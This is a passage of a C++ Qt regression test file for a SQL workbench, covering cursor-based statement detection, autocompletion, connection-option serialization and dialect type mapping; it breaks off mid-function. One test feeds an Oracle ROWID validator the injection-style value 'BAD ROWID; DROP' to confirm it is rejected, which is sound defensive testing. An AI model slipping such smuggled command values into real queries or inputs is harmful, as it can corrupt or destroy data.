        const auto read = [&](QString marked) {
            const auto pos = marked.indexOf('|');
            marked.remove(pos, 1);
            pane.editor->setPlainText(marked);
            auto cursor = pane.editor->textCursor();
            cursor.setPosition(int(pos));
            pane.editor->setTextCursor(cursor);
            return pane.statementAtCursor().trimmed();
        };
        const auto expected = driver == quesail::DatabaseKind::SQLServer ? first : first.chopped(1);
        QCOMPARE(read(first + "|\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " \t | \nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + "|  SELECT 2;"), expected);
        QCOMPARE(read(first + " -- 只读|预览\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " -- 只读预览|\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " /* 只读|预览 */\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " /* 只读预览 */ |\nDELETE FROM archive;"), expected);
        QVERIFY(read(first + " /* 注释 */ |SELECT 2;").contains("SELECT 2"));
        QVERIFY(read(first + "\n-- 标题|\nSELECT 2;").contains("SELECT 2"));
        QVERIFY(read(first + " SELECT '-- 文字|';").contains("文字"));
        if (driver == quesail::DatabaseKind::MySQL) {
            QCOMPARE(read(first + " # 只读|\nDELETE FROM archive;"), expected);
            QVERIFY(read(first + " --5|;").contains("--5"));
        }
        QVERIFY(read(first + "  |SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "|SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "\n|SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "\n-- header\nSEL|ECT 2;").contains("SELECT 2"));
    }
}

void WorkbenchRegressionTest::testCurrentStatementTerminator() {
    quesail::ConnectionProfile profile;
    profile.driver = quesail::DatabaseKind::SQLServer;
    QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
    pane.setConnectionCapabilities(profile.driver, true);
    const QString lead = QChar(0xfeff) + QString::fromUtf8("SELECT '😀';");
    const QString merge = QString::fromUtf8("\n-- 合并\nMERGE INTO t USING s ON t.id=s.id WHEN MATCHED THEN DELETE");
    const auto atMerge = [&](const QString &tail, int *begin) {
        pane.editor->setPlainText(lead + merge + tail);
        auto cursor = pane.editor->textCursor();
        cursor.setPosition(int(lead.size() + merge.indexOf("MERGE")));
        pane.editor->setTextCursor(cursor);
        return pane.statementAtCursor(begin);
    };
    int start = -1;
    QCOMPARE(atMerge("; SELECT 2;", &start), merge + ";");
    QCOMPARE(start, int(lead.size()));
    QCOMPARE(atMerge(";\nGO\nSELECT 2;", &start), merge + ";");
    QCOMPARE(atMerge("", &start), merge);
    pane.setConnectionCapabilities(quesail::DatabaseKind::PostgreSQL, true);
    pane.editor->setPlainText("SELECT 1; SELECT 2;");
    QCOMPARE(pane.statementAtCursor(&start), QString("SELECT 1"));
    QCOMPARE(start, 0);
}

void WorkbenchRegressionTest::testDesktopCompletionScope() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::PostgreSQL, DatabaseKind::MySQL}) {
        auto snap = std::make_shared<MetadataSnapshot>();
        snap->driver = kind;
        snap->database = "app";
        snap->schema = kind == DatabaseKind::PostgreSQL ? "public" : "app";
        snap->searchPath = {snap->schema};
        snap->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        snap->verified = snap->columnsComplete = snap->tablesComplete = true;
        MetadataObject table;
        table.database = snap->database;
        table.schema = snap->schema;
        table.kind = "table";
        table.name = "users";
        table.columns = {{"id", "int"}, {"name", "text"}, {"DisplayName", "text"}, {"total.cost", "int"}};
        snap->objects.push_back(table);
        table.name = "orders";
        table.columns = {{"id", "int"}, {"amount", "int"}};
        snap->objects.push_back(table);

        QString sql;
        int caret = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, snap->database, snap->schema, false);
        controller.setMetadataSnapshot(snap, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        const auto request = [&](QString input) {
            caret = int(input.indexOf('|'));
            sql = input.remove(caret, 1);
            ready.clear();
            controller.request(SqlCompletionController::Activation::Manual);
        };
        const auto column = [&](const QString &label) {
            const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
            for (const auto &item : result.items)
                if (item.kind == "column" && item.label == label) return item.insertText;
            return QString{};
        };
        request(QString::fromUtf8("/* 金额😀 */ SELECT id，n|ame FROM users;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto fullWidth = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto name = std::find_if(fullWidth.items.cbegin(), fullWidth.items.cend(), [](const auto &item) {
            return item.kind == "column" && item.label == "name";
        });
        QVERIFY(name != fullWidth.items.cend());
        QCOMPARE(name->begin, sql.indexOf("name"));
        QCOMPARE(name->end, name->begin + 4);

        request(QString::fromUtf8("/* 金额😀 */ SELECT u.*| FROM users u;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto projection = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto all = std::find_if(projection.items.cbegin(), projection.items.cend(), [](const auto &item) {
            return item.label == QStringLiteral("展开全部字段");
        });
        QVERIFY(all != projection.items.cend());
        QCOMPARE(all->begin, sql.lastIndexOf('*'));
        QCOMPARE(all->end, caret);
        QVERIFY(all->insertText.startsWith("id, u.name, "));
        QCOMPARE(all->cursor, all->insertText.size());

        const auto path = snap->schema + ".users";
        request(QString::fromUtf8("/* 金额😀 */ SELECT %1.|* FROM %1;").arg(path));
        QTRY_VERIFY(!ready.isEmpty());
        const auto qualified = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto expanded = std::find_if(qualified.items.cbegin(), qualified.items.cend(), [](const auto &item) {
            return item.label == QStringLiteral("展开全部字段");
        });
        QVERIFY(expanded != qualified.items.cend());
        QCOMPARE(expanded->begin, caret);
        QCOMPARE(expanded->end, caret + 1);
        QVERIFY(expanded->insertText.startsWith("id, " + path + ".name, "));
        QCOMPARE(expanded->cursor, expanded->insertText.size());

        request(QString::fromUtf8("/* 金额😀 */ SELECT ab|s -- 保留参数\n(-2); SELECT 3;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto functions = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto absItem = std::find_if(functions.items.cbegin(), functions.items.cend(), [](const auto &item) {
            return item.label == "ABS";
        });
        QVERIFY(absItem != functions.items.cend());
        auto editedCall = sql;
        editedCall.replace(absItem->begin, absItem->end - absItem->begin, absItem->insertText);
        QCOMPARE(editedCall, QString::fromUtf8("/* 金额😀 */ SELECT ABS -- 保留参数\n(-2); SELECT 3;"));
        QCOMPARE(absItem->cursor, 3);
        request("WITH users AS (SELECT 1 AS custom_id) SELECT | FROM users");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("custom_id"), QString("custom_id"));
        QVERIFY(column("name").isEmpty());
        request("WITH users AS (SELECT 1 AS custom_id) SELECT n| FROM users");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("name").isEmpty());
        request("SELECT | FROM users u JOIN orders o ON u.id=o.id");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("id").isEmpty());
        QCOMPARE(column("u.id"), QString("u.id"));
        QCOMPARE(column("o.id"), QString("o.id"));
        controller.setQualifyColumnsWithAlias(true);
        request(QStringLiteral("/* 中文😀 */ SELECT na|me FROM users u"));
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("u.name"), QString("u.name"));
        const auto qualifiedResult = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto aliasItem = std::find_if(qualifiedResult.items.cbegin(), qualifiedResult.items.cend(),
            [](const auto &item) { return item.label == "u.name"; });
        QVERIFY(aliasItem != qualifiedResult.items.cend());
        auto edited = sql;
        edited.replace(aliasItem->begin, aliasItem->end - aliasItem->begin, aliasItem->insertText);
        QCOMPARE(edited, QStringLiteral("/* 中文😀 */ SELECT u.name FROM users u"));
        QCOMPARE(aliasItem->cursor, 6);
        request("SELECT u.na| FROM users u");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("name"), QString("name"));
        controller.setQualifyColumnsWithAlias(false);
        request("SELECT na| FROM users u");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("name"), QString("name"));
        request("UPDATE users SET id=3, |");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("id").isEmpty());
        QCOMPARE(column("name"), QString("name"));
        request("SELECT | FROM users WHERE (");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("total.cost"), kind == DatabaseKind::PostgreSQL ? QString("\"total.cost\"") : QString("`total.cost`"));
        if (kind == DatabaseKind::PostgreSQL) {
            request("SELECT | FROM users AS u(k, title)");
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("k"), QString("k"));
            QCOMPARE(column("title"), QString("title"));
            QVERIFY(column("name").isEmpty() && column("id").isEmpty());
            QCOMPARE(column("DisplayName"), QString("\"DisplayName\""));
        }
        // Check the desktop snapshots too. MySQL puts the other table in a
        // related database, PostgreSQL stores both schemas in the same snapshot.
        auto local = std::make_shared<MetadataSnapshot>(*snap);
        table.name = "users";
        table.schema = "archive";
        table.columns = {{"id", "int"}, {"external_key", "int"}};
        if (kind == DatabaseKind::PostgreSQL) {
            local->objects.push_back(table);
            controller.setMetadataSnapshot(local, {});
        } else {
            auto archive = std::make_shared<MetadataSnapshot>(*snap);
            archive->database = archive->schema = table.database = "archive";
            archive->searchPath = {archive->schema};
            archive->objects = {table};
            auto unrelated = std::make_shared<MetadataSnapshot>(*archive);
            unrelated->identity = "different-connection";
            unrelated->objects.first().columns = {{"wrong_field", "int"}};
            auto foreign = std::make_shared<MetadataSnapshot>(*unrelated);
            foreign->database = "archive_foreign";
            auto invalid = std::make_shared<MetadataSnapshot>(*archive);
            invalid->database = "archive_invalid";
            invalid->invalidated = true;
            controller.setMetadataSnapshot(local, {unrelated, foreign, invalid, archive});
            const QString assignment = QString::fromUtf8("/* 订单😀 */ SELECT 1 INTO @'订单-key'; SELECT ");
            request(assignment + QString::fromUtf8("@`订| FROM `users`; SELECT 2;"));
            QTRY_VERIFY(!ready.isEmpty());
            const auto variables = qvariant_cast<EditorCompletionResult>(ready.first().first());
            const auto variable = std::find_if(variables.items.cbegin(), variables.items.cend(), [](const auto &item) {
                return item.kind == "variable" && item.label == QString::fromUtf8("@`订单-key`");
            });
            QVERIFY(variable != variables.items.cend());
            auto completed = sql;
            completed.replace(variable->begin, variable->end - variable->begin, variable->insertText);
            QCOMPARE(completed, assignment + QString::fromUtf8("@`订单-key` FROM `users`; SELECT 2;"));
            const QString prelude = QString::fromUtf8("-- 订单😀\nDELIMITER $$\n"
                "CREATE PROCEDURE archive.report_users(IN p_id INT) BEGIN SELECT u.");
            const QString tail = " FROM `users` u WHERE u.id=p_id; END$$\nDELIMITER ;\nSELECT name FROM users;";
            request(prelude + "`ex|t" + tail);
            QTRY_VERIFY(!ready.isEmpty());
            const auto routineItems = qvariant_cast<EditorCompletionResult>(ready.first().first());
            const auto entry = std::find_if(routineItems.items.cbegin(), routineItems.items.cend(),
                [](const auto &item) { return item.kind == "column" && item.label == "external_key"; });
            QVERIFY(entry != routineItems.items.cend());
            auto applied = sql;
            applied.replace(entry->begin, entry->end - entry->begin, entry->insertText);
            QCOMPARE(applied, prelude + "`external_key`" + tail);
            request(prelude + "|" + tail);
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("external_key"), QString("external_key"));
            QVERIFY(column("wrong_field").isEmpty() && column("name").isEmpty());
        }
        const QString lead = QString::fromUtf8("/* 查询😀 */ SELECT * FROM ");
        const QString suffix = QString::fromUtf8(" /* 保留 */ .users; SELECT 2");
        request(lead + "ar|chive" + suffix);
        QTRY_VERIFY(!ready.isEmpty());
        const auto namespaces = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto owner = std::find_if(namespaces.items.cbegin(), namespaces.items.cend(), [](const auto &item) {
            return item.label == "archive";
        });
        QVERIFY(owner != namespaces.items.cend());
        QCOMPARE(owner->kind, kind == DatabaseKind::PostgreSQL ? QString("schema") : QString("database"));
        QCOMPARE(owner->cursor, 7);
        auto completedSource = sql;
        completedSource.replace(owner->begin, owner->end - owner->begin, owner->insertText);
        QCOMPARE(completedSource, lead + "archive" + suffix);
        QVERIFY(std::none_of(namespaces.items.cbegin(), namespaces.items.cend(), [](const auto &item) {
            return item.label == "archive_foreign" || item.label == "archive_invalid" || item.kind == "table";
        }));
        request("SELECT | FROM users JOIN archive.users ON 1=1");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("archive.users.id"), QString("archive.users.id"));
        QCOMPARE(column(snap->schema + ".users.id"), snap->schema + ".users.id");
        QCOMPARE(column("external_key"), QString("external_key"));
        QVERIFY(column("id").isEmpty() && column("users.id").isEmpty() && column("wrong_field").isEmpty());
        request("SELECT * FROM users JOIN archive.users ON archive.users.|");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("external_key"), QString("external_key"));
        QVERIFY(column("name").isEmpty());
        request(QString::fromUtf8("/* 查询😀 */ sf|; SELECT 2"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        QVERIFY(!result.items.isEmpty());
        const auto &item = result.items.front();
        QCOMPARE(item.kind, QString("snippet"));
        QCOMPARE(item.insertText.mid(item.cursor, item.selection), QString("table_name"));
        QCOMPARE(sql.replace(item.begin, item.end - item.begin, item.insertText),
                 QString::fromUtf8("/* 查询😀 */ SELECT * FROM table_name; SELECT 2"));
    }
}

void WorkbenchRegressionTest::testMigrationBigintPreservation() {
    // BIGINT must never be narrowed to INT during cross-dialect mapping.
    const QString mssqlToPg = quesail::mapColumnTypeBetweenDialects(
        QStringLiteral("BIGINT"), quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::PostgreSQL);
    QCOMPARE(mssqlToPg.toUpper(), QStringLiteral("BIGINT"));

    const QString mysqlToMssql = quesail::mapColumnTypeBetweenDialects(
        QStringLiteral("BIGINT"), quesail::DatabaseKind::MySQL, quesail::DatabaseKind::SQLServer);
    QCOMPARE(mysqlToMssql.toUpper(), QStringLiteral("BIGINT"));
}

void WorkbenchRegressionTest::testSprintACloudAuthSnowflakeAndProxy() {
    quesail::ConnectionProfile p;
    p.driver = quesail::DatabaseKind::Snowflake;
    p.host = QStringLiteral("acct.snowflakecomputing.com");
    p.port = 443;
    p.user = QStringLiteral("analyst");
    p.tls = false;
    p.advanced.snowflakeAuthMode = quesail::SnowflakeAuthMode::KeyPair;
    p.advanced.snowflakePrivateKeyFile = QStringLiteral("/tmp/nonexistent-key.p8");
    p.cloudAuth.provider = quesail::CloudAuthProvider::AwsIamRds;
    p.cloudAuth.profileName = QStringLiteral("dev-sso");
    p.secretReference.kind = quesail::SecretManagerKind::HashiCorpVault;
    p.secretReference.referenceUri = QStringLiteral("vault://kv/data/db#token");
    p.proxy.type = quesail::ConnectionProxyType::Http;
    p.proxy.host = QStringLiteral("proxy.corp.local");
    p.proxy.port = 8443;
    p.proxy.user = QStringLiteral("proxy_user");
    p.proxy.password = QStringLiteral("synthetic-proxy-val");
    p.proxy.savePassword = true;

    QVERIFY(quesail::usesDynamicCredentials(p));
    QVERIFY(quesail::snowflakeUsesExternalAuth(p));
    QVERIFY(quesail::usesExternalDatabaseAuth(p));
    QVERIFY(quesail::supportsConnectionProxy(quesail::DatabaseKind::Snowflake));
    QVERIFY(quesail::supportsConnectionProxy(quesail::DatabaseKind::BigQuery));
    QVERIFY(!quesail::supportsConnectionProxy(quesail::DatabaseKind::Access));
    QVERIFY(!quesail::supportsConnectionProxy(quesail::DatabaseKind::SQLite));

    // Proxy password must never be emitted to serialized connection options JSON.
    const QJsonObject json = quesail::connectionOptionsJson(p);
    const QByteArray bytes = QJsonDocument(json).toJson(QJsonDocument::Compact);
    QVERIFY(!bytes.contains("synthetic-proxy-val"));

    quesail::ConnectionProfile restored;
    restored.driver = p.driver;
    quesail::readConnectionOptions(restored, json);
    QCOMPARE(restored.advanced.snowflakeAuthMode, quesail::SnowflakeAuthMode::KeyPair);
    QCOMPARE(restored.advanced.snowflakePrivateKeyFile, p.advanced.snowflakePrivateKeyFile);
    QCOMPARE(restored.cloudAuth, p.cloudAuth);
    QCOMPARE(restored.secretReference, p.secretReference);
    QCOMPARE(restored.proxy.type, quesail::ConnectionProxyType::Http);
    QCOMPARE(restored.proxy.host, QStringLiteral("proxy.corp.local"));
    QCOMPARE(restored.proxy.port, 8443);
    QCOMPARE(restored.proxy.user, QStringLiteral("proxy_user"));
    QVERIFY(restored.proxy.savePassword);
    QVERIFY(restored.proxy.password.isEmpty());
    QVERIFY(p != restored);
    restored.proxy.password = p.proxy.password;
    p.host = restored.host;
    p.port = restored.port;
    p.user = restored.user;
    p.tls = restored.tls;
    QCOMPARE(restored.proxy, p.proxy);

    // Snowflake JDBC auth property mapping
    p.password = QStringLiteral("synthetic-key-pass");
    const auto kpProps = quesail::buildSnowflakeJdbcAuthProperties(p);
    QCOMPARE(kpProps.size(), 3);
    QCOMPARE(kpProps[0].second, QStringLiteral("SNOWFLAKE_JWT"));
    QCOMPARE(kpProps[1].second, QStringLiteral("/tmp/nonexistent-key.p8"));
    QCOMPARE(kpProps[2].second, QStringLiteral("synthetic-key-pass"));

    p.advanced.snowflakeAuthMode = quesail::SnowflakeAuthMode::ExternalBrowserSso;
    const auto ssoProps = quesail::buildSnowflakeJdbcAuthProperties(p);
    QCOMPARE(ssoProps.size(), 1);
    QCOMPARE(ssoProps[0].first, QStringLiteral("authenticator"));
    QCOMPARE(ssoProps[0].second, QStringLiteral("externalbrowser"));

    // Proxy validation catches conflict with SSH tunnel & valid config passes
    quesail::validateConnectionProxy(p);
    p.ssh.enabled = true;
    bool threwConflict = false;
    try {
        quesail::validateConnectionProxy(p);
    } catch (const std::runtime_error &) {
        threwConflict = true;
    }
    QVERIFY(threwConflict);
}

void WorkbenchRegressionTest::testSprintB1NavigationDisplayAndClone() {
    const QStringList prefixes = quesail::parseHiddenTablePrefixes(QStringLiteral("t_, tbl_, T_ , sys_tmp_"));
    QCOMPARE(prefixes.size(), 3);
    QCOMPARE(prefixes.first(), QStringLiteral("sys_tmp_")); // longest-first

    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("tbl_orders"), prefixes), QStringLiteral("orders"));
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("T_Users"), prefixes), QStringLiteral("Users"));
    // Never strip when remainder would be empty
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("t_"), prefixes), QStringLiteral("t_"));
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("customers"), prefixes), QStringLiteral("customers"));

    QCOMPARE(quesail::formatCompactRowCount(-1), QString());
    QCOMPARE(quesail::formatCompactRowCount(0), QStringLiteral("0"));
    QCOMPARE(quesail::formatCompactRowCount(999), QStringLiteral("999"));
    QCOMPARE(quesail::formatCompactRowCount(1250), QStringLiteral("1.3K"));
    QCOMPARE(quesail::formatCompactRowCount(15000), QStringLiteral("15K"));
    QCOMPARE(quesail::formatCompactRowCount(2400000), QStringLiteral("2.4M"));
    QCOMPARE(quesail::formatCompactRowCount(1500000000LL), QStringLiteral("1.5B"));

    QVariantMap props;
    props.insert(QStringLiteral("TABLE_ROWS"), 4200);
    const auto rows = quesail::extractTableRowCount(props);
    QVERIFY(rows.has_value());
    QCOMPARE(*rows, qint64(4200));

    QCOMPARE(quesail::defaultCloneTableName(QStringLiteral("orders")), QStringLiteral("orders_copy"));
}

void WorkbenchRegressionTest::testInsertStatusAfterDiagnostics() {
    quesail::ConnectionProfile profile;
    profile.driver = quesail::DatabaseKind::SQLServer;
    QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
    pane.setConnectionCapabilities(profile.driver, true);
    auto *status = pane.findChild<QLabel *>("sqlCheckStatus");
    QVERIFY(status);
    for (const QString &source : {QString("VALUES (1, 42)"), QString("SELECT 1, 42 FROM src")}) {
        const QString text = "INSERT INTO dst(id, score) " + source;
        pane.editor->setPlainText(text);
        auto caret = pane.editor->textCursor();
        caret.setPosition(int(text.indexOf("42")) + 1);
        pane.editor->setTextCursor(caret);
        QTRY_VERIFY(status->text().contains("score"));
        pane.editor->diagnosticStatusChanged("检查已更新");
        QVERIFY(status->text().contains("score"));
        QVERIFY(status->toolTip().contains("检查已更新"));
        caret.setPosition(0);
        pane.editor->setTextCursor(caret);
        QTRY_COMPARE(status->text(), QString("检查已更新"));
    }
}

void WorkbenchRegressionTest::testInsertProjectionPairs() {
    using D = quesail::sql::Dialect;
    const auto pair = [](D dialect, QString text, int ordinal, QString value = {}) {
        const int caret = int(text.indexOf('|'));
        QVERIFY(caret >= 0);
        text.remove(caret, 1);
        const auto match = quesail::findInsertColumnValuePair(text, caret, dialect);
        QCOMPARE(match.valid, ordinal >= 0);
        if (ordinal < 0)
            return;
        QCOMPARE(match.columnIndex, ordinal);
        QCOMPARE(match.columnCount, 3);
        QCOMPARE(match.columnName, QString("abc").mid(ordinal, 1));
        QCOMPARE(text.mid(match.colStart, match.colLength), match.columnName);
        QCOMPARE(text.mid(match.valStart, match.valLength), value);
    };
    const QString insert = QStringLiteral("SELECT '🌱;';\nINSERT INTO dst(a,b,c) ");
    for (auto dialect : {D::SQLServer, D::MySQL, D::PostgreSQL, D::SQLite, D::Oracle}) {
        pair(dialect, insert + "SELECT DISTINCT x, COALESCE(y, '甲,|乙') AS n, z FROM src",
             1, "COALESCE(y, '甲,乙') AS n");
        pair(dialect, insert + "SELECT count(*), 2 * 3, (SELECT |1 FROM src)", 2, "(SELECT 1 FROM src)");
        pair(dialect, "INSERT INTO dst(a,|b,c) SELECT x, /*,*/ y, z FROM src", 1, "y");
        pair(dialect, insert + "SELECT x, y, z FROM src UNION ALL SELECT 4,|5,6", 1, "5");
        pair(dialect, insert + "SELECT x, | FROM src", 1);
        pair(dialect, insert + "SELECT 1,2, |", 2);
        pair(dialect, insert + "VALUES (1,,|3)", 2, "3");
        pair(dialect, insert + "SELECT a, t.*, |z FROM src t", -1);
        pair(dialect, insert + "SELECT a,b,c FROM s WHERE a IN (SELECT |x FROM t)", -1);
        pair(dialect, "INSERT INTO dst SELECT |x,y,z FROM s", -1);
    }
    pair(D::SQLServer, insert + "SELECT TOP (10) PERCENT WITH TIES |x, y, z FROM src ORDER BY x", 0, "x");
    pair(D::SQLServer, insert + "SELECT TOP |10 x, y, z FROM src", -1);
    pair(D::SQLServer, insert + "SELECT 1,2,3\nGO -- end\nSELECT |4", -1);
    pair(D::PostgreSQL, insert + "WITH q AS (SELECT 1) SELECT 1, |2, 3 FROM q", 1, "2");
    pair(D::PostgreSQL, insert + "SELECT DISTINCT ON (x,y) |x, y, z FROM src", 0, "x");
    pair(D::PostgreSQL, insert + "SELECT ARRAY[1,2], |2, 3", 1, "2");
    pair(D::PostgreSQL, insert + "VALUES (ARRAY[1,2], |2, 3)", 1, "2");
    pair(D::PostgreSQL, insert + "SELECT 1,2,3 RETURNING |b", -1);
}

void WorkbenchRegressionTest::testSprintB2SqlEditorHelpers() {
    const QString sql =
        QStringLiteral("-- 注释不影响匹配\n"
                       "INSERT INTO users (id, email, full_name, note)\n"
                       "VALUES (1, 'a,b@example.com', COALESCE('张', '三'), 'ok'),\n"
                       "       (2, 'second@example.com', '李四', 'row2');");

    // Cursor on email value in row 1
    const int row1EmailPos = sql.indexOf(QStringLiteral("a,b@example.com"));
    const auto m1 = quesail::findInsertColumnValuePair(sql, row1EmailPos + 3, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m1.valid);
    QCOMPARE(m1.columnIndex, 1);
    QCOMPARE(m1.columnCount, 4);
    QCOMPARE(m1.columnName, QStringLiteral("email"));
    QCOMPARE(sql.mid(m1.colStart, m1.colLength), QStringLiteral("email"));
    QCOMPARE(sql.mid(m1.valStart, m1.valLength), QStringLiteral("'a,b@example.com'"));

    // Cursor inside nested COALESCE in row 1 (after Chinese UTF-8 multibyte text)
    const int coalescePos = sql.indexOf(QStringLiteral("'三'"));
    const auto m2 = quesail::findInsertColumnValuePair(sql, coalescePos + 1, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m2.valid);
    QCOMPARE(m2.columnIndex, 2);
    QCOMPARE(m2.columnName, QStringLiteral("full_name"));
    QCOMPARE(sql.mid(m2.valStart, m2.valLength), QStringLiteral("COALESCE('张', '三')"));

    // Cursor on second value in multi-row tuple 2
    const int row2Pos = sql.indexOf(QStringLiteral("'row2'"));
    const auto m3 = quesail::findInsertColumnValuePair(sql, row2Pos + 2, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m3.valid);
    QCOMPARE(m3.columnIndex, 3);
    QCOMPARE(m3.columnName, QStringLiteral("note"));
    QCOMPARE(sql.mid(m3.valStart, m3.valLength), QStringLiteral("'row2'"));

    // Cursor on column name pairs with tuple 1
    const int colNotePos = sql.indexOf(QStringLiteral("note)"));
    const auto m4 = quesail::findInsertColumnValuePair(sql, colNotePos + 1, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m4.valid);
    QCOMPARE(m4.columnIndex, 3);
    QCOMPARE(sql.mid(m4.valStart, m4.valLength), QStringLiteral("'ok'"));

    // Object identifier lookup at cursor
    const QString query = QStringLiteral("SELECT * FROM \"sales\".\"orders\" JOIN customers ON 1=1;");
    const auto qIdent = quesail::findObjectIdentifierAtCursor(
        query, query.indexOf(QStringLiteral("orders")) + 2, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(qIdent.valid);
    QCOMPARE(qIdent.schema, QStringLiteral("sales"));
    QCOMPARE(qIdent.object, QStringLiteral("orders"));

    const auto uIdent = quesail::findObjectIdentifierAtCursor(
        query, query.indexOf(QStringLiteral("customers")) + 3, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(uIdent.valid);
    QVERIFY(uIdent.schema.isEmpty());
    QCOMPARE(uIdent.object, QStringLiteral("customers"));
}

void WorkbenchRegressionTest::testSprintCDamengVarcharAndOracleRowId() {
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(100)"), QStringLiteral("C"), 100, 300),
             QStringLiteral("VARCHAR(100 CHAR)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(300)"), QStringLiteral("B"), 100, 300),
             QStringLiteral("VARCHAR(300 BYTE)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR2(120)"), QString(), 0, 0, QStringLiteral("CHAR")),
             QStringLiteral("VARCHAR2(120 CHAR)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("INT"), QStringLiteral("B"), 0, 4, QStringLiteral("CHAR")),
             QStringLiteral("INT"));

    QCOMPARE(quesail::applyDamengVarcharUnitPreference(QStringLiteral("varchar(64)"), QStringLiteral("char")),
             QStringLiteral("VARCHAR(64 CHAR)"));
    QCOMPARE(quesail::applyDamengVarcharUnitPreference(QStringLiteral("VARCHAR(64 BYTE)"), QStringLiteral("CHAR")),
             QStringLiteral("VARCHAR(64 BYTE)"));

    QVERIFY(quesail::isValidOracleRowId(QStringLiteral("AAAR3qAAEAAAACHAAA")));
    QVERIFY(!quesail::isValidOracleRowId(QString()));
    QVERIFY(!quesail::isValidOracleRowId(QStringLiteral("BAD ROWID; DROP")));

    // Oracle PK alter with lowercase custom constraint name must quote both DROP and ADD cleanly;
    // system-generated SYS_C* constraint names must not be reused on ADD CONSTRAINT.
    quesail::ConnectionProfile ora;
    ora.driver = quesail::DatabaseKind::Oracle;
    quesail::TableDefinition before;
    before.exists = true;
    before.node.schema = QStringLiteral("APP");
    before.node.object = QStringLiteral("ITEMS");
    before.primaryKeyName = QStringLiteral("pk_items_custom");
    quesail::TableColumn c1;
    c1.originalName = c1.name = QStringLiteral("ID");
    c1.type = QStringLiteral("NUMBER(10,0)");
    c1.nullable = false;
    c1.primaryKey = 1;
    quesail::TableColumn c2;
    c2.originalName = c2.name = QStringLiteral("CODE");
    c2.type = QStringLiteral("VARCHAR2(32 BYTE)");
    c2.nullable = false;
    before.columns = {c1, c2};

    quesail::TableDefinition after = before;
    after.columns[1].primaryKey = 2;
    const QStringList customStmts = quesail::tableChangeSql(ora, before, after);
    QVERIFY(customStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" DROP CONSTRAINT \"pk_items_custom\"")));
    QVERIFY(customStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" ADD CONSTRAINT \"pk_items_custom\" PRIMARY KEY (\"ID\", \"CODE\")")));

    before.primaryKeyName = QStringLiteral("SYS_C0012345");
    after.primaryKeyName = before.primaryKeyName;
    const QStringList sysStmts = quesail::tableChangeSql(ora, before, after);
    QVERIFY(sysStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" DROP CONSTRAINT \"SYS_C0012345\"")));
    QVERIFY(sysStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" ADD PRIMARY KEY (\"ID\", \"CODE\")")));
}

void WorkbenchRegressionTest::testSprintDAiTemperatureAndGridEnhancements() {
    // 1. AI sampling temperature persistence, clamping, and protocol omission rules
    QTemporaryDir aiDir;
    QVERIFY(aiDir.isValid());
    const QString workspace = quesail::localStorePath(aiDir.path());

    quesail::AiProfile pLow;
    pLow.id = QStringLiteral("temp-low");
    pLow.name = QStringLiteral("Low Temp");
    pLow.endpoint = QStringLiteral("https://api.example.com/v1/chat/completions");
    pLow.model = QStringLiteral("gpt-4o");
    pLow.temperature = 0.2;

    quesail::AiProfile pDefault;
    pDefault.id = QStringLiteral("temp-default");
    pDefault.name = QStringLiteral("Default Temp");
    pDefault.endpoint = QStringLiteral("https://api.example.com/v1/responses");
    pDefault.api = quesail::AiApi::OpenAiResponses;
    pDefault.model = QStringLiteral("gpt-4o");
